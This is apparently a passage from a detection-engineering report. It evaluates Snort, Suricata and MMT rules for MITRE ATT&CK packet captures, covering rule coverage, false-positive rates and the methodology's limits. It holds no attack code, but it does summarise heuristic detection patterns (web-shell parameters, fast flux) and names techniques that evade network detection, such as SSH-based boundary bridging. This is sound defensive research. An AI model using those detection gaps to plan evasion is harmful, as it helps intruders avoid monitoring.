- ATT&CK: T1200 https://attack.mitre.org/techniques/T1200/ — Hardware Additions
- CAPEC: none found — searched: the ATT&CK T1200 page (Suricata writer)
- CVE: none found — searched: fetch_intel.py T1200, the ATT&CK page (no vulnerability involved)

### No rule (T1599.001-Network_Boundary_Bridging-SSH1) — T1599.001 Network Boundary Bridging (iptables NAT changes over an SSH exec channel)

**Attack.** The attacker, holding SSH access to a boundary device, changes its iptables NAT rules so traffic the
boundary used to block can cross it. In this capture the commands run in an SSH exec channel. The lab trace
(ssh-iptables-1) is a real OpenSSH 9.6p1 session.

**Signal.** None usable. The iptables commands are encrypted after key exchange; the banners, KEXINIT and HASSH match
the benign SSH traces and the sizes overlap benign sessions. The effect, new flows crossing the boundary, would need a
baseline of what the boundary used to allow.

**Rule logic.** No rule was written in any engine; there is no rule file for this capture. A rule on "an SSH session to
the boundary device" would be presence-only and fire on every admin session, including the capture's own benign traces.
Detecting the new flows needs a learned baseline, which Snort and Suricata cannot build from a trace (feasibility.md,
Known limits); MMT additionally has no `ssh` field to read.

**Look-alikes.** Every administrator SSH session to a firewall or router looks the same on the wire, which is why no
rule exists. The Dropbear rules 657, 1093625 and 1094602 gave 0 on this trace.

**Evasions.** Nothing to evade on the wire: the evidence is the device's changed rule set and its logs, or new flows
judged against a baseline.

**Sources.**
- Attack: https://www.rfc-editor.org/rfc/rfc4253.txt — SSH transport layer: commands in the session are encrypted after key exchange
- Detection: none found — searched: rulegen/mmt-G4.md, rulegen/snort-G4.md, rulegen/suricata-G4.md (no network signal; the effect needs a baseline)

**References.**
- ATT&CK: T1599.001 https://attack.mitre.org/techniques/T1599/001/ — Network Boundary Bridging: Network Address Translation Traversal (name and URL from the lab notes in lab/shared/G4)
- CAPEC: none found — searched: the three writer reports' no-rule notes
- CVE: none found — searched: the three writer reports (configuration change over a valid login, no vulnerability)

### No rule (T1599.001-Network_Boundary_Bridging-SSH2) — T1599.001 Network Boundary Bridging (iptables NAT changes in an interactive SSH shell)

**Attack.** The same technique as the SSH1 capture: the attacker changes a boundary device's iptables NAT rules to
bridge the boundary, this time typing the commands in an interactive SSH shell (a PTY) instead of an exec channel. The
lab trace (ssh-iptables-2) is a real OpenSSH 9.6p1 session.

**Signal.** None usable. The PTY session is encrypted after key exchange, and its banners, KEXINIT and HASSH match the
benign SSH traces. As with SSH1, the effect (new outbound flows the boundary used to block) would need a baseline.

**Rule logic.** No rule was written in any engine; there is no rule file for this capture. The Snort writer notes that
detecting the effect needs a baseline Snort cannot learn from a trace (feasibility.md, Known limits); the Suricata
writer reaches the same conclusion, and the MMT writer adds that mmt-dpi exposes no `ssh` field. A presence-only SSH
rule would fire on the capture's own benign traces.

**Look-alikes.** Any interactive admin SSH session to a firewall or router is the same on the wire, which is why no rule
exists. The Dropbear rules 657, 1093625 and 1094602 gave 0 on this trace.

**Evasions.** Nothing to evade on the wire: the evidence is on the device (rule set, shell history, logs) or in flows
judged against a baseline.

**Sources.**
- Attack: https://www.rfc-editor.org/rfc/rfc4253.txt — SSH transport layer: the interactive session is encrypted after key exchange
- Detection: none found — searched: rulegen/mmt-G4.md, rulegen/snort-G4.md, rulegen/suricata-G4.md (no network signal; the effect needs a baseline)

**References.**
- ATT&CK: T1599.001 https://attack.mitre.org/techniques/T1599/001/ — Network Boundary Bridging: Network Address Translation Traversal (name and URL from the lab notes in lab/shared/G4)
- CAPEC: none found — searched: the three writer reports' no-rule notes
- CVE: none found — searched: the three writer reports (configuration change over a valid login, no vulnerability)

## 1. Dataset

Unchanged since batch 3 (DSpace item re-checked 2026-12-06: same bitstreams, 2,063,806,788-byte tarball, 6 pcaps).
Detection on the 35 captures is not scored.

## 2. Selection, lab traffic and writers

- **Captures:** batch 3's 35 (`evidence/selection.tsv` lists them with the re-run's rules). Writers got the same
  metadata lines, without the paper's Table 4 cells.
- **Lab traffic:** batch 3's traces, unchanged (`lab/shared/G1..G4/`, including FakeTLS v3), plus the four look-alike
  scenarios from cyberlab #77 (`lab/shared/benign-lookalikes/`, real tools: BIND with short-TTL rotating answers,
  xrdp + rdesktop, TLS by IP, plain-HTTP PE stub download). Writers added 7 small traces (`lab/<engine>/<group>/`),
  crafted ones labelled as such.
- **Default benign set:** the 8 `benign-noise` scenarios plus the 4 look-alikes, applied per the skills' tag table.
- **Ids:** MMT 600–669, Snort 1093401–1093659, Suricata 1094401–1094659 (unused elsewhere in the repo).
- **Environment:** the DGX (arm64); Snort 3.7.3.0 and Suricata 7.0.17 as before; MMT through the skills' new
  `mmt_shim.sh` on `us26-improve/mmt-plugins:dev`; the improved cyberlab checkout of branch
  `feat/77-80-us26-batch3-labs`; this branch on the DGX as `srg-attack-us26-b3r`.

## 3. Rules per capture

| Capture | MMT | Snort 3 | Suricata 7 |
|---|---|---|---|
| T1039-Data_from_Network_Shared_Drive-SMB | 600 | 1093401 | 1094401 |
| T1087.002-Account_Discovery-HTTP | 601, 606 | 1093405, 1093406 | 1094410, 1094411 |
| T1112-Modify_Registry-WINREG | 602 | 1093410 | 1094420, 1094421 |
| T1207-Rogue_Domain_Controller-DCERPC | 603, 604 | 1093415 | 1094430 |
| T1615-Group_Policy_Discovery-TCP | 605 | 1093420 | 1094440 |
| T1534-Internal_Spear-phishing-SMTP | 615 | 1093450 | 1094450 |
| T1566.001-Phishing-SMTP | 616 | 1093455, 1093456 | 1094455, 1094456 |
| T1566.002-Phishing | 623 | 1093460 | 1094460 |
| T1589.002-Gather_Victim_Identity_Information-SMTP | 617 | 1093465, 1093466 | 1094465 |
| T1667-Email_Bombing-TCP | 618, 619 | 1093470 | 1094470 |
| T1189-Drive-by_Compromise-HTTP1 | 620, 626 | 1093475, 1093476 | 1094475 |
| T1189-Drive-by_Compromise-HTTP2 | 621, 622, 626 | 1093480, 1093481, 1093482 | 1094480 |
| T1505.003-Server_Software_Component-HTTP | 624, 625 | 1093485, 1093486, 1093487 | 1094485, 1094486, 1094487 |
| T1041-Exfiltration_Over_C2_Channel-HTTP | 630, 631, 640 | 1093520, 1093521 | 1094520, 1094521 |
| T1104-Multi-Stage_Channels | 632 | 1093530, 1093531 | 1094525, 1094526 |
| T1665-Hide_Infrastructure-HTTP | 633 | — | — |
| T1573.002-Encrypted_Channel-SSL | — | — | — |
| T1001.003-Data_Obfuscation-TLS | 634 | 1093541, 1093542 | 1094530 |
| T1496-Resource_Hijacking | 635, 636 | 1093550, 1093551, 1093552 | 1094535, 1094536 |
| T1218.010-System_Binary_Proxy_Execution-TLS | 637 | — | 1094540 |
| T1537-Transfer_Data_to_Cloud_Account-TCP | 638 | 1093560 | 1094545 |
| T1567.002-Exfiltration_over_Web_Service-TCP | 639 | — | — |
| T1585.001-Establish_Accounts-TCP | — | — | — |
| T1018-Remote_System_Discovery-TCP | 650 | 1093590 | 1094590 |
| T1602.001-Data_from_Configuration_Repository-SNMP | 651, 652 | 1093595 | 1094591, 1094592 |
| T1011-Exfiltration_Over_Other_Network_Medium-TCP | 656 | 1093600 | 1094593 |
| T1542.005-Pre-OS_Boot-TFTP | 653 | 1093605 | 1094594, 1094595 |
| T1105-Ingress_Tool_Transfer-FTP | 654, 655 | 1093610, 1093611 | 1094596, 1094598 |
| T1570-Lateral_Tool_Transfer-FTP | 655 | 1093615, 1093616 | 1094599, 1094600 |
| T1568.001-Dynamic_Resolution-DNS | 658 | 1093620 | 1094601 |
| T1001.002-Data_Obfuscation-SSH | — | — | — |
| T1021.004-Remote_Services-SSH | — | — | — |
| T1200-Hardware_Additions-SSH | 657 | 1093625 | 1094602 |
| T1599.001-Network_Boundary_Bridging-SSH1 | — | — | — |
| T1599.001-Network_Boundary_Bridging-SSH2 | — | — | — |

29 captures have a rule in at least one engine and 25 in all three. No rule in any engine: T1573.002
(new, see above), T1585.001, T1001.002, T1021.004 and both T1599.001 captures. Engine gaps: T1665 (MMT 633 only; Snort
and Suricata cannot compute Metasploit's URI checksum), T1567.002 (MMT 639 presence-only; Snort and Suricata dropped
it because `www.googleapis.com` does not identify Drive), T1218.010 (no Snort rule: the capture is TLS).

## 4. Combined load and cross-fire (`evidence/crossfire/`)

- **Load:** Snort loads 45 rules (41 alerting + 4 helpers), Suricata 41 (39 + 2), MMT compiles 38 files with no
  warning and loads 39 properties.
- **Cross-fire:** each ruleset on 389 lab traces (68 batch-3 incl. look-alikes and writer extras, 264 batch-2, 57
  pilot): 1,167 replays, all rc=0. **Every alerting rule fires on its own capture's lab trace or on its writer's added
  trace** (`hits.csv`).
- **Benign lab hits:** only the expected ones: the Snort and Suricata fast-flux rules on `dns-cdn` (6 each, the
  PARTIAL cap) and the executable-download policy rules (Snort 1093481, Suricata 1094480, MMT 622) on
  `http-exe-download` (2 each, reported as base rate).
- **New weakness:** MMT 633 (T1665, Metasploit URI checksum) fires once each on batch-2's dirb and gobuster traces and
  on two pilot port-scan traces. An 8-bit URI checksum matches about 1 in 256 random URIs, so wordlist scans trigger it.
- Other cross-batch hits are as in batch 3 (nmap SYN rules on the pilot port scans, executable rules on batch-2 wget
  traces, web-shell rules on the pilot's Ares and DVWA traces).

## 5. The six published pcaps

One hit: Suricata 1094600 (T1570, MZ on an FTP-style data port) fires twice on the pilot's T1046 nmap capture
(`pilot-pcaps/detection.csv`). Batch 3's rules fired on none.

## 6. False positives on the CSE-CIC-IDS2018 benign subset (`evidence/fp/`)

Same subset and scorer as batch 3; all 612 replays rc=0, rule hashes unchanged during the run.

| Ruleset | FP flows | FPR (one-way) | Raw alerts | Unmapped alerts | Distinct sids |
|---|---:|---:|---:|---:|---:|
| MMT (re-run) | 97 | 0.0000228 | 23,239 | 22,740 (all rule 658) | 4 |
| Snort 3 (re-run) | 79,582 | 0.0187 | 87,784 | 0 | 2 |
| Suricata 7 (re-run) | 110,056 | 0.0258 | 121,685 | 0 | 2 |
| MMT / Snort / Suricata (batch 3) | 441,160 / 165,525 / 100,191 | 0.1036 / 0.0389 / 0.0235 | | | |

| Rule | FP flows (alerts) | Reading (`fp/per_sid_characterization.txt`) |
|---|---:|---|
| Suricata 1094601 (fast flux, heuristic, PARTIAL) | 109,891 (121,520) | internal resolver answers (sport 53, private to private) |
| Snort 1093620 (fast flux, heuristic, PARTIAL) | 79,413 (87,615) | same |
| MMT 658 (fast flux, set replacement) | 1 (22,740 unmapped) | reported tuple is the answered addresses; fires in 188 captures |
| Snort 1093481, Suricata 1094480 (executable over HTTP, policy) | 169, 165 | real downloads, Internet to host on port 80 |
| MMT 639 (googleapis.com SNI, presence-only) | 54 | real Google API use |
| MMT 624 (`cmd=` parameter, heuristic) | 41 (444) | ordinary web parameters named `cmd` |
| MMT 656 (raw data to 8080, heuristic) | 1 | one non-HTTP connection to 8080 |

The MMT image with plugins dropped 106,929 oversized reports at `input.max_message_size 32824`; the 262144 run
dropped none and gave the same counts.

## 7. Findings

- **Look-alike scenarios work as a predictor, not as a gate.** Both fast-flux rules that failed `dns-cdn` were the
  two biggest FP sources on the benign subset, as predicted. The skills only cap such a rule at PARTIAL; a rule that
  alerts on a gating look-alike should be held back (or shipped disabled) until redesigned, and the report should
  carry the scenario's count.
- **A single look-alike invites fitting to it.** MMT 658 was designed against `dns-cdn`'s known behaviour (half the
  addresses kept) and passes it, yet fires on real CDN rotation. The scenario needs variants (full rotation, several
  CDNs, CNAME chains), and the skills should keep a held-out look-alike that writers do not read.
- **MMT rules must report the flow they fire on.** Rule 658 reports the answered addresses, so the per-flow scorer
  cannot map its alerts and the MMT FPR looks 200× better than it is. The MMT skill should require the triggering
  packet's 5-tuple in the alert, and `fp_score.py` should flag unmapped alerts in the headline.
- **Typed plugin fields cut raw-payload parsing almost in half** (22/29 → 13/38) with the same lab verdicts.
- **Checksums:** every writer again measured 0 alerts in Snort's and Suricata's default checksum mode on the lab
  traces; the evaluation runs `-k none`.
- **Label syntax:** every writer hit the wrappers' key=value label rule; the skill text should give that form.
- **The feasibility notes carry batch-3 rules.** Two Suricata writers' DCE/RPC and Caldera rules follow the tested
  excerpts in `feasibility.md`, which came from batch-3 rules (section 9).

## 8. Fairness

- Writers got only the technique ids and metadata lines; the datasets were `chmod 000` from 14:28 to 15:24 CET
  (restored to 700 for the evaluation). They were told not to open batch-3 rules, reports or results, GitHub issues, the
  engine-limits example or the plugin generator's US26 use-case pages. Each writer's report lists what it saw: file and
  folder names from listings and globs, three grep lines from the plugin use-case pages (MMT G4), batch-2 rules read as
  syntax patterns (MMT G1), the other group's Caldera trace (MMT G1), and a few read-only `git log`/`git ls-remote`
  calls.
- **Not blind with respect to batch 3:** the skill text names the batch-3 failure modes (CDN answers, RDP over TLS,
  the FakeTLS zero bytes) and `feasibility.md` carries tested excerpts derived from batch-3 rules; the look-alike
  scenarios were chosen from batch 3's benign-subset results. So the re-run's benign-subset FPR measures the improved
  workflow on data that shaped it; it is not an independent estimate. A clean test needs batch 4's techniques.
- No rule changed after the evaluation.

## Reproduction

`evidence/scripts/`: `writer-env.sh` (the writers' DGX env), `env-b3r.sh`, `eval3r.sh`, `crossfire3.sh`,
`collect3r.sh`, `fpchar3r.py`; the harness is batch 3's (`examples/2026-12-06-attack-us26-batch3/evidence/scripts/README.md`).
The MMT image needs the plugin generator branch's `mkdev.sh` recipe (DGX `~/experiments/us26-improve/plugins/`).

## What is committed and what is not (CC BY-NC-ND 4.0)

Committed: rules, writer reports, lab traces (< 1 MB, SHA256SUMS), aggregate CSVs and scripts. Not committed: dataset
pcaps and flow CSVs, CSE-CIC-IDS2018 data, alert tables, anything with a dataset or CIC address, third-party tool
sources. Not in the site catalog (`NOT_IN_CATALOG`) until scored.

## Citation

- Dataset: F. J. Muñoz Calle, R. M. Estepa Alonso, A. Estepa Alonso, J. E. Díaz Verdejo, *Dataset of MITRE ATT&CK
  Enterprise network attack PCAPNG*, idUS, Universidad de Sevilla, 2026. https://doi.org/10.12795/11441/188391, CC BY-NC-ND 4.0.
  Used for non-commercial research. No part of the dataset is redistributed.
- Paper: J. Muñoz-Calle, R. Estepa, A. Estepa, J. E. Díaz-Verdejo, "Detection capability and operational usability of
  network IDS Snort: A study based on MITRE ATT&CK framework", *Computers & Security* 172 (2027) 105189.
  https://www.sciencedirect.com/science/article/pii/S0167404826003652
- Benign traffic: CSE-CIC-IDS2018, Canadian Institute for Cybersecurity and Communications Security Establishment,
  https://www.unb.ca/cic/datasets/ids-2018.html
